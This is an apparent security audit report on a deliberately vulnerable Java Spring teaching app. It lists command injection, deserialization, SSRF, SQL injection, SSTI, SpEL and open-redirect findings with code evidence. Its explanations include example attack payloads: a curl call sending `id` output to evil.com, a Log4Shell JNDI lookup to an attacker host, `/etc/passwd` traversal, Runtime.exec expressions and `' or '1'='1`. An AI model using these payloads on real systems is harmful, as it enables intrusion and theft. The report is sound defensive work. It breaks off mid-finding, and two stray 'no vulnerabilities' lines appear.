
## src/main/java/org/joychou/RMI/Server.java

### [MEDIUM] Unauthenticated RMI export and registry binding
- **File**: `src/main/java/org/joychou/RMI/Server.java:19`
- **CWE**: CWE-306
- **Evidence**:
```
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The server exports a remote object and binds it in the default RMI registry with no authentication, authorization, access control, or security manager. Any client that can reach the registry/exported object can look up `"Hello"` and invoke its methods. If `Hello` exposes sensitive operations, an unauthenticated remote attacker can trigger them; even with only `sayHello()`, the service is exposed without a trust boundary.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS command injection via `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
```
- **Explanation**: The user-controlled `filepath` query parameter is concatenated directly into a shell command string executed via `sh -c`. An attacker can supply `filepath=/tmp;cat /etc/passwd` (as shown in the javadoc) or `$(...)`/backtick payloads to execute arbitrary commands with the privileges of the application process, e.g. `/codeinject?filepath=x;id` or `/codeinject?filepath=$(curl evil.com/$(id))`. The endpoint is also unauthenticated, so any remote client can trigger it.

### [CRITICAL] OS command injection and SSRF via `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```
String host = request.getHeader("host");
...
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The attacker-controlled `Host` header is concatenated into a `curl` shell command. A request with `Host: evil.com;id` (or `Host: $(id)`) executes arbitrary shell commands on the server. Additionally, because the header is passed to `curl`, the endpoint can be abused to make the server issue requests to arbitrary hosts (SSRF), e.g. `Host: http://169.254.169.254/latest/meta-data`, leaking internal service responses through the returned stream.

### [MEDIUM] Shell command built by string concatenation despite filter (bypass-prone)
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:57`
- **CWE**: CWE-78
- **Evidence**:
```
String filterFilePath = SecurityUtil.cmdFilter(filepath);
...
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filterFilePath};
```
- **Explanation**: The endpoint relies solely on `SecurityUtil.cmdFilter` to sanitize input before concatenating the result into a shell command. If the filter is a blacklist (or misses shell metacharacters such as `$()`, backticks, `;`, `&`, `|`, newlines), the same injection as the first endpoint is reachable. The filter's correctness cannot be verified from this file, and the shell-based construction remains unsafe even when the filter works. The endpoint is also unauthenticated.

### [HIGH] Unauthenticated command-execution endpoints
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:24`
- **CWE**: CWE-306
- **Evidence**:
```
@GetMapping("/codeinject")
public String codeInject(String filepath) throws IOException {
```
- **Explanation**: All three endpoints (`/codeinject`, `/codeinject/host`, `/codeinject/sec`) are exposed without any authentication or authorization checks (no `@PreAuthorize`, no security filter, no role requirement). Any unauthenticated remote client can invoke them, turning the injection flaws above into unauthenticated remote code execution.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] Reflected Origin with credentialed CORS (`/cors/vuln/origin`)
- **File**: `src/main/java/org/joychou/controller/Cors.java:28`
- **CWE**: CWE-942 (Improper Authorization / CORS misconfiguration)
- **Evidence**:
```java
String origin = request.getHeader("origin");
response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
return info;
```
- **Explanation**: The endpoint echoes the request's `Origin` header back verbatim as `Access-Control-Allow-Origin` while also sending `Access-Control-Allow-Credentials: true`. Any website can make a cross-origin request with the victim's cookies attached; the browser will accept the response because the reflected origin matches. This lets an attacker read authenticated responses (and, combined with other endpoints, perform actions) on behalf of the victim. The endpoint is explicitly labeled `/vuln/origin`, confirming it is an intentional insecure pattern.

### [HIGH] Reflected Origin with credentialed CORS (`/cors/sec/checkOrigin`)
- **File**: `src/main/java/org/joychou/controller/Cors.java:113`
- **CWE**: CWE-942
- **Evidence**:
```java
if (origin != null && SecurityUtil.checkURL(origin) == null) {
    return "Origin is not safe.";
}
response.setHeader("Access-Control-Allow-Origin", origin);
response.setHeader("Access-Control-Allow-Credentials", "true");
return LoginUtils.getUserInfo2JsonStr(request);
```
- **Explanation**: The whitelist check only rejects origins for which `SecurityUtil.checkURL(origin)` returns null; any origin that passes the check is reflected back with credentials enabled. If `checkURL` is bypassable (e.g., substring/suffix matching, or null-handling quirks), an attacker-controlled origin is echoed with `Access-Control-Allow-Credentials: true`, exposing authenticated user data (`LoginUtils.getUserInfo2JsonStr(request)`) to cross-origin scripts. Additionally, when `Origin` is absent, `setHeader(..., null)` is called, which is invalid and can cause errors/undefined behavior. The endpoint returns the current user's info, making the CORS misconfiguration directly exploitable for data theft.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Insecure Java deserialization of untrusted cookie data (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:49`
- **CWE**: CWE-502
- **Evidence**:
```
Cookie cookie = getCookie(request, Constants.REMEMBER_ME_COOKIE);
...
String rememberMe = cookie.getValue();
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
```
- **Explanation**: The `rememberMe` cookie value is base64-decoded and passed directly to `ObjectInputStream.readObject()` with no class filtering. An attacker can craft a serialized payload (e.g., a Commons-Collections gadget chain, as the class javadoc itself demonstrates), base64-encode it, and set it as the cookie. On request to `/deserialize/rememberMe/vuln`, the server deserializes the attacker-controlled object, executing arbitrary code (e.g., `open -a Calculator`). This is unauthenticated remote code execution.

### [CRITICAL] Jackson polymorphic deserialization with default typing enabled (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:91`
- **CWE**: CWE-502
- **Evidence**:
```
ObjectMapper mapper = new ObjectMapper();
mapper.enableDefaultTyping();
try {
    Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: `enableDefaultTyping()` causes Jackson to instantiate arbitrary classes named in the JSON payload. The `payload` parameter is attacker-controlled (request parameter), and `readValue(payload, Object.class)` deserializes it into arbitrary objects. An attacker can supply a JSON payload referencing a gadget class (e.g., `org.jsecurity.realm.jndi.JndiRealmFactory` as shown in the commented-out example, or other known Jackson gadget chains) to trigger remote code execution or JNDI lookups (SSRF/LDAP injection). This endpoint is unauthenticated.

### [HIGH] Blacklist-based deserialization filter is bypassable
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76`
- **CWE**: CWE-502
- **Evidence**:
```
AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
in.readObject();
```
- **Explanation**: The "security" endpoint relies on a blacklist-based `AntObjectInputStream` rather than an allowlist. Blacklists are inherently incomplete — any gadget class not on the list (or classes reachable via subclass/proxy chains) can still be deserialized, and the endpoint still performs `readObject()` on attacker-controlled cookie data. The javadoc even notes that commons-collections 3.2.2+ disables `InvokerTransformer`, implying the filter depends on library version behavior. This is not a robust defense against untrusted deserialization; an allowlist-based approach (e.g., `ObjectInputFilter` with an explicit allowed-class set) is required.

### [LOW] Exception stack trace leaked to client
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:96`
- **CWE**: CWE-209
- **Evidence**:
```
} catch (IOException e) {
    e.printStackTrace();
}
```
- **Explanation**: The Jackson endpoint prints full stack traces (including internal class names and paths) to the server log/response path on error, and the `/rememberMe/security` endpoint returns the exception message (`e.toString()`) to the caller. This leaks internal implementation details that can aid attackers in crafting deserialization payloads.

## src/main/java/org/joychou/controller/Fastjson.java

### [SEVERITY] CRITICAL Fastjson deserialization RCE via untrusted JSON parsing
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```
JSONObject ob = JSON.parseObject(params);
return ob.get("name").toString();
```
- **Explanation**: The endpoint accepts an arbitrary `@RequestBody String` and passes it directly to `JSON.parseObject()` with no type restrictions or safe-mode features. With vulnerable fastjson versions (e.g., 1.2.x), a crafted JSON payload containing `@type` and attacker-controlled fields (as demonstrated by the embedded `main()` payload using `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl`) triggers arbitrary code execution during parsing. An unauthenticated remote attacker can POST a malicious JSON body to `/fastjson/deserialize` and achieve RCE on the server. The `main()` method itself embeds a working exploit payload, confirming the attack path.

### [SEVERITY] MEDIUM Exception details leaked to client
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:26`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
} catch (Exception e) {
    return e.toString();
}
```
- **Explanation**: The raw exception string (including class names, stack-trace-adjacent details, and internal class names) is returned to the caller, aiding attackers in crafting further exploits against the deserialization endpoint.

## src/main/java/org/joychou/controller/FileUpload.java

### [HIGH] Path traversal in arbitrary file upload (arbitrary file write)
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22
- **Evidence**:
```
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: `file.getOriginalFilename()` is attacker-controlled and is concatenated directly onto `/tmp/` without sanitization. A filename like `../../some/path/evil.jsp` (or any path writable by the app) causes `Files.write` to write the attacker-supplied bytes to an arbitrary location. Since this endpoint (`/file/upload`) performs no validation at all, an attacker can overwrite or create arbitrary files (e.g., web-accessible content, config files) with attacker-controlled content.

### [HIGH] Path traversal in picture upload (arbitrary file write)
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:144`
- **CWE**: CWE-22
- **Evidence**:
```
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: Even though the picture endpoint validates suffix/MIME/content, the final write still uses the raw original filename. A filename containing `../` segments escapes `/tmp/`, allowing the attacker to write an image file to an arbitrary path (e.g., into a web root or application directory), bypassing the intended upload-folder restriction.

### [MEDIUM] Path traversal in file deletion (arbitrary file deletion)
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:92`
- **CWE**: CWE-22
- **Evidence**:
```
String filePath = UPLOADED_FOLDER + fileName;
...
deleteFile(filePath);
```
- **Explanation**: `filePath` is built from the unsanitized original filename and passed to `deleteFile()`, which calls `new File(filePath).delete()`. A filename such as `../../target.jpg` causes the application to delete an arbitrary file the process can write/delete (e.g., existing images or other files with an image-like suffix), leading to data loss.

### [LOW] Unvalidated filename handling causing exceptions / null dereference
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:90`
- **CWE**: CWE-20
- **Evidence**:
```
String Suffix = fileName.substring(fileName.lastIndexOf("."));
```
- **Explanation**: If the uploaded filename contains no `.`, `lastIndexOf(".")` returns -1 and `substring(-1)` throws `StringIndexOutOfBoundsException`, producing a 500 error. Similarly, a null `getOriginalFilename()` causes an NPE. This is a robustness/availability issue rather than a direct exploit.

### [LOW] Static mutable `randomFilePath` shared across requests
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:36`
- **CWE**: CWE-362
- **Evidence**:
```
private static String randomFilePath = "";
```
- **Explanation**: `randomFilePath` is a static field mutated per request in `convert()` and read in `uploadPicture()`. Concurrent uploads race on this value, causing files to be deleted/left behind incorrectly (e.g., one request deletes another request's temp file, or temp files are never cleaned up). This is a concurrency/integrity weakness, not a direct exploit.

## src/main/java/org/joychou/controller/Jwt.java

### [MEDIUM] JWT session cookie set without HttpOnly flag
- **File**: `src/main/java/org/joychou/controller/Jwt.java:44`
- **CWE**: CWE-1004
- **Evidence**:
```
cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The `USER_COOKIE` cookie carries the JWT used for authentication, but it is never marked `HttpOnly` (and no `SameSite` attribute is set). Any script running in the page (e.g., via an XSS flaw) can read the cookie with `document.cookie` and exfiltrate the token, allowing an attacker to replay it as the authenticated user. The cookie should be created with `cookie.setHttpOnly(true)` and a `SameSite` attribute (e.g., via `Set-Cookie` with `SameSite=Lax`/`Strict`).

_No vulnerabilities found._

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Unauthenticated JNDI injection via attacker-controlled log message (Log4Shell)
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-502
- **Evidence**:
```
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The `token` request parameter is passed directly to `logger.error(...)` without sanitization. With a vulnerable Log4j version, the attacker supplies a payload such as `${jndi:ldap://attacker-host:1389/...}`, causing Log4j to perform a JNDI lookup and load attacker-controlled remote code/resources — leading to remote code execution, data exfiltration, or internal network access. The endpoint is also unauthenticated and reflects the token back, so any remote client can trigger the lookup. The `main` method (lines 24-27) also logs an unsanitized JNDI payload. Fix by upgrading Log4j to a patched version and never logging untrusted input.

## src/main/java/org/joychou/controller/PathTraversal.java

### [CRITICAL] Arbitrary file read via unvalidated path traversal
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:43`
- **CWE**: CWE-22
- **Evidence**:
```
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
...
File f = new File(imgFile);
if (f.exists() && !f.isDirectory()) {
    byte[] data = Files.readAllBytes(Paths.get(imgFile));
    return new String(Base64.encodeBase64(data));
}
```
- **Explanation**: The `/path_traversal/vul` endpoint takes a user-supplied `filepath` parameter and passes it directly to `new File(imgFile)` and `Files.readAllBytes(Paths.get(imgFile))` with no validation, canonicalization, or allowlist. An attacker can request `/path_traversal/vul?filepath=../../../../../etc/passwd` (or an absolute path such as `/etc/passwd`) and receive the file contents base64-encoded in the response. This yields arbitrary local file read (e.g., `/etc/passwd`, application config, credentials, keys), with the base64 encoding merely obfuscating the output rather than protecting it.

### [HIGH] Arbitrary file read via `/path_traversal/sec` endpoint (filter bypass / unverified)
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:31`
- **CWE**: CWE-22
- **Evidence**:
```
if (SecurityUtil.pathFilter(filepath) == null) {
    logger.info("Illegal file path: " + filepath);
    return "Bad boy. Illegal file path.";
}
return getImgBase64(filepath);
```
- **Explanation**: The "secure" endpoint relies entirely on `SecurityUtil.pathFilter(filepath)` returning non-null to permit the read. The filter's implementation is not shown, so its correctness cannot be verified; the endpoint still passes the raw, uncanonicalized `filepath` to `getImgBase64`, which reads it directly. If the filter is bypassable (e.g., via absolute paths, symlinks, URL-encoded traversal, or null-return semantics), the same arbitrary file read is reachable. The check also logs the raw path, which can be used for log injection. Treat this endpoint as unverified and do not rely on it without reviewing `SecurityUtil`.

_No vulnerabilities found._

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Unauthenticated arbitrary expression execution leading to remote code execution
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-94 (Improper Control of Generation of Code) / CWE-95
- **Evidence**:
```
@RequestMapping("/vuln1")
public String vuln1(HttpServletRequest req) throws Exception{
    String express = WebUtils.getRequestBody(req);
    System.out.println(express);
    ExpressRunner runner = new ExpressRunner();
    DefaultContext<String, Object> context = new DefaultContext<String, Object>();
    Object r = runner.execute(express, context, null, true, false);
    System.out.println(r);
    return r.toString();
}
```
- **Explanation**: The `/vuln1` endpoint takes the raw request body and passes it directly to `ExpressRunner.execute(...)` with no security restrictions (no `setForbidInvokeSecurityRiskMethods(true)`, no `addSecureMethod` allowlist). QLExpress evaluates the expression and can invoke arbitrary Java methods, including class loading and reflection (e.g., the documented `classLoader.loadClass('Hello').newInstance()` pattern). An unauthenticated remote attacker can POST a crafted expression to `/vuln1` and achieve arbitrary code execution / RCE on the server. The response body also reflects the result, enabling direct exploitation and data exfiltration.

### [HIGH] Global static security configuration is set but never reset, and is not enforced on the vulnerable endpoint
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:36`
- **CWE**: CWE-732 / CWE-16 (Incorrect default permissions / insecure configuration)
- **Evidence**:
```
QLExpressRunStrategy.setForbidInvokeSecurityRiskMethods(true);
// Can only call java.lang.String#length()
QLExpressRunStrategy.addSecureMethod(String.class, "length");
```
- **Explanation**: `QLExpressRunStrategy` is a process-wide static configuration. The `/sec` endpoint mutates this global state (forbidding risky methods and allowing only `String#length`) but never restores it. Because `/vuln1` does not set or reset this state, the security posture of the endpoint depends on request ordering: after any `/sec` request, `/vuln1` may be inadvertently restricted, and conversely the intended secure behavior is not guaranteed for `/vuln1` at all. More importantly, `/vuln1` remains fully unrestricted regardless of this global state, so the "secure" path is not actually enforced where it is needed. This is a fragile, non-thread-safe, order-dependent configuration that must not be relied upon for isolation between endpoints.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] Command injection via Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```
@GetMapping("/runtime/exec")
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    ...
    Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` request parameter is passed directly to `Runtime.exec()` with no validation or sanitization. Any unauthenticated caller can hit `/rce/runtime/exec?cmd=<arbitrary command>` and execute arbitrary OS commands on the server with the application's privileges.

### [CRITICAL] Command injection via ProcessBuilder with shell
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
```
- **Explanation**: The user-controlled `cmd` is passed to `/bin/sh -c`, giving an attacker full shell command execution. The endpoint is exposed via GET with no authentication or authorization.

### [CRITICAL] Remote code execution via JS engine load()
- **File**: `src/main/java/org/joychou/controller/Rce.java:99`
- **CWE**: CWE-94
- **Evidence**:
```
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` parameter is interpolated into a JavaScript `load()` call and evaluated by the Nashorn engine. An attacker can supply a URL to a remote script (e.g., one containing `java.lang.Runtime.getRuntime().exec(...)`), achieving arbitrary code execution. The format string also allows injection of additional JS if the URL contains quotes.

### [CRITICAL] Unsafe YAML deserialization
- **File**: `src/main/java/org/joychou/controller/Rce.java:112`
- **CWE**: CWE-502
- **Evidence**:
```
@GetMapping("/vuln/yarm")
public void yarm(String content) {
    Yaml y = new Yaml();
    y.load(content);
}
```
- **Explanation**: `new Yaml()` uses the default (unsafe) constructor, so `y.load(content)` instantiates arbitrary Java objects from attacker-controlled YAML. A crafted payload (e.g., a `ScriptEngineManager`/`URLClassLoader` chain) triggers remote code execution. Note the sibling endpoint `/sec/yarm` correctly uses `SafeConstructor` and is not vulnerable.

### [CRITICAL] Arbitrary code execution via GroovyShell
- **File**: `src/main/java/org/joychou/controller/Rce.java:128`
- **CWE**: CWE-94
- **Evidence**:
```
@GetMapping("groovy")
public void groovyshell(String content) {
    GroovyShell groovyShell = new GroovyShell();
    groovyShell.evaluate(content);
}
```
- **Explanation**: The `content` parameter is evaluated directly by a Groovy shell. Any unauthenticated caller can execute arbitrary Groovy/Java code (e.g., `content="open -a Calculator".execute()`), leading to full server compromise.

### [HIGH] Unauthenticated exposure of all RCE endpoints
- **File**: `src/main/java/org/joychou/controller/Rce.java:27`
- **CWE**: CWE-306
- **Evidence**:
```
@RestController
@RequestMapping("/rce")
public class Rce {
```
- **Explanation**: The controller has no authentication, authorization, or access-control annotations. All endpoints (`/rce/runtime/exec`, `/rce/ProcessBuilder`, `/rce/jscmd`, `/rce/vuln/yarm`, `/rce/groovy`) are reachable by any network client, making the above vulnerabilities directly exploitable remotely.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL injection via string concatenation in JDBC endpoint
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```
String sql = "select * from users where username = '" + username + "'";
```
- **Explanation**: The `username` request parameter is concatenated directly into the SQL statement executed via `Statement`. An attacker can inject arbitrary SQL (e.g., `joychou' or '1'='1`) to bypass authentication, dump the entire `users` table including passwords, or perform further actions. The endpoint also returns the raw `password` column in the response body, compounding the impact.

### [CRITICAL] SQL injection via PreparedStatement misuse (concatenated SQL)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: The SQL is built by concatenating user input before being passed to `prepareStatement`, so the placeholder protection is never applied. The endpoint is exploitable with the same injection payloads as the raw `Statement` endpoint, exposing all usernames and passwords.

### [CRITICAL] SQL injection via MyBatis mapper (vuln01)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```
return userMapper.findByUserNameVuln01(username);
```
- **Explanation**: The `username` parameter is passed unsanitized to a mapper method documented as vulnerable (`select * from users where username = 'joychou' or '1'='1'`). An attacker can inject `' or '1'='1` to retrieve all users, including passwords.

### [CRITICAL] SQL injection via MyBatis mapper (vuln02)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```
return userMapper.findByUserNameVuln02(username);
```
- **Explanation**: The `username` parameter is passed unsanitized to a mapper method documented as vulnerable (`like '%joychou' or '1'='1%'`). An attacker can inject `' or '1'='1` to bypass the filter and dump the users table.

### [CRITICAL] SQL injection via MyBatis ORDER BY (vuln03)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```
return userMapper.findByUserNameVuln03(sort);
```
- **Explanation**: The `sort` parameter is passed unsanitized into an ORDER BY clause (`select * from users order by id desc-- asc`). An attacker can inject arbitrary SQL via the sort parameter, e.g., `id desc--`, to manipulate the query and extract data.

### [HIGH] Sensitive credential disclosure in API responses
- **File**: `src/main/java/org/joychou/controller/SQLI.java:72`
- **CWE**: CWE-200
- **Evidence**:
```
String res_pwd = rs.getString("password");
String info = String.format("%s: %s\n", res_name, res_pwd);
```
- **Explanation**: The `/jdbc/vuln`, `/jdbc/sec`, and `/jdbc/ps/vuln` endpoints return the `password` column of every matching user in the HTTP response body (and log it). Any caller of these endpoints — including unauthenticated users — can retrieve stored credentials.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] Unauthenticated SSRF via URLConnection (`/ssrf/urlConnection/vuln`)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:46`
- **CWE**: CWE-918
- **Evidence**:
```
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The endpoint passes the attacker-controlled `url` directly to `HttpUtils.URLConnection` with no protocol allowlist, no SSRF hook, and no host validation. The javadoc even documents `file:///etc/passwd` as a working payload. An unauthenticated attacker can read arbitrary local files (`file://`), reach internal services, and probe the network.

### [CRITICAL] Unauthenticated SSRF via HttpURLConnection (`/ssrf/HttpURLConnection/vuln`)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:89`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpURLConnection/vuln")
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
```
- **Explanation**: No protocol restriction or SSRF protection is applied; the raw `url` is fetched server-side. Attackers can reach internal/metadata endpoints and read internal resources.

### [CRITICAL] Unauthenticated SSRF / arbitrary file read via `openStream` (`/ssrf/openStream`)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:130`
- **CWE**: CWE-918
- **Evidence**:
```
URL u = new URL(url);
...
inputStream = u.openStream(); // send request
```
- **Explanation**: The endpoint opens any attacker-supplied URL (including `file://`, `ftp://`, `jar:`, etc.) and streams the response body back to the client. No protocol check, no SSRF hook, no authentication. The javadoc documents `file:///etc/passwd` as a working payload, enabling arbitrary local file disclosure.

### [HIGH] Unauthenticated SSRF via HttpAsyncClients (`/ssrf/HttpSyncClients/vuln`)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:267`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpSyncClients/vuln")
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: The attacker-controlled URL is fetched with no validation or SSRF hook, allowing internal network access and response-content disclosure.

### [HIGH] Unauthenticated SSRF via RestTemplate (`/ssrf/restTemplate/vuln1` and `/ssrf/restTemplate/vuln2`)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:281`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/restTemplate/vuln1")
public String RestTemplateUrlBanRedirects(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttpBanRedirects(url, headers);
}
```
```
@GetMapping("/restTemplate/vuln2")
public String RestTemplateUrl(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: Both endpoints pass the raw `url` to the service layer with no protocol/host validation or SSRF hook. Attackers can issue server-side requests to internal services and read responses.

### [HIGH] Unauthenticated SSRF via Hutool HttpUtil (`/ssrf/hutool/vuln`)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:300`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/hutool/vuln")
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: The attacker-controlled URL is fetched directly with no validation or SSRF hook, enabling internal network access and response disclosure.

### [HIGH] SSRF bypass via DNS rebinding (`/ssrf/dnsrebind/vuln`)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:310`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/dnsrebind/vuln")
public String DnsRebind(String url) {
    java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
    if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
        return "Dangerous url";
    }
    return HttpUtil.get(url);
}
```
- **Explanation**: The endpoint only checks the URL without redirects and then fetches it with redirects enabled, so a validated public URL can redirect to an internal address. It also globally mutates `networkaddress.cache.negative.ttl` to 0, disabling negative DNS caching and enabling DNS-rebinding attacks against the check. An attacker can bypass the SSRF check and reach internal services.

### [MEDIUM] Global security property mutation (`/ssrf/dnsrebind/vuln`)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:310`
- **CWE**: CWE-16
- **Evidence**:
```
java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
```
- **Explanation**: The endpoint permanently changes JVM-wide DNS negative-cache TTL to 0 for all requests, degrading DNS caching and enabling rebinding-based SSRF. This is a global, unauthenticated configuration change.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection via Apache Velocity
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-94
- **Evidence**:
```
@GetMapping("/velocity")
public void velocity(String template) {
    Velocity.init();

    VelocityContext context = new VelocityContext();

    context.put("author", "Elliot A.");
    context.put("address", "217 E Broadway");
    context.put("phone", "555-1337");

    StringWriter swOut = new StringWriter();
    Velocity.evaluate(context, swOut, "test", template);
}
```
- **Explanation**: The `template` request parameter is passed directly to `Velocity.evaluate(...)`, allowing attacker-controlled Velocity expressions to be evaluated. An attacker can inject Velocity/Java reflection payloads to execute arbitrary code in the application JVM, leading to remote code execution and full compromise of the host/service.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL injection leading to remote code execution (vuln1)
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-94 (Improper Control of Generation of Code)
- **Evidence**:
```
@RequestMapping("/spel/vuln1")
public String spel_vuln1(String value) {
    ExpressionParser parser = new SpelExpressionParser();
    return parser.parseExpression(value).getValue().toString();
}
```
- **Explanation**: The `value` request parameter is parsed directly as a SpEL expression and evaluated with the default evaluation context, which permits arbitrary type references and method calls. An unauthenticated attacker can supply an expression such as `T(java.lang.Runtime).getRuntime().exec("...")` to execute arbitrary commands on the server.

### [CRITICAL] SpEL injection leading to remote code execution (vuln2)
- **File**: `src/main/java/org/joychou/controller/SpEL.java:40`
- **CWE**: CWE-94 (Improper Control of Generation of Code)
- **Evidence**:
```
@RequestMapping("spel/vuln2")
public String spel_vuln2(String value) {
    StandardEvaluationContext context = new StandardEvaluationContext();
    SpelExpressionParser parser = new SpelExpressionParser();
    Expression expression = parser.parseExpression(value, new TemplateParserContext());
    Object x = expression.getValue(context);    // trigger vulnerability point
    return x.toString();   // response
}
```
- **Explanation**: User-controlled input is parsed with `TemplateParserContext` and evaluated against a `StandardEvaluationContext`, which allows full SpEL evaluation including `T(...)` type references and method invocation. An attacker can submit a template expression (e.g. `#{T(java.lang.Runtime).getRuntime().exec('...')}`) to achieve arbitrary code execution and read results via the response.

Note: the `spel/sec` endpoint uses `SimpleEvaluationContext.forReadOnlyDataBinding()`, which restricts evaluation to read-only data binding and is not exploitable in the same way; it is not reported.

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open redirect via Spring view name `redirect:`
- **File**: `src/main/java/org/joychou.controller/URLRedirect.java:32`
- **CWE**: CWE-601
- **Evidence**:
```
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The `url` request parameter is concatenated directly into the redirect view name with no validation. An attacker can supply an absolute external URL (e.g. `?url=https://evil.example/phish`) and the browser is redirected off-site, enabling phishing, credential harvesting, and OAuth/SSO token leakage.

### [HIGH] Open redirect via manually set Location header
- **File**: `src/main/java/org/joychou.controller/URLRedirect.java:45`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
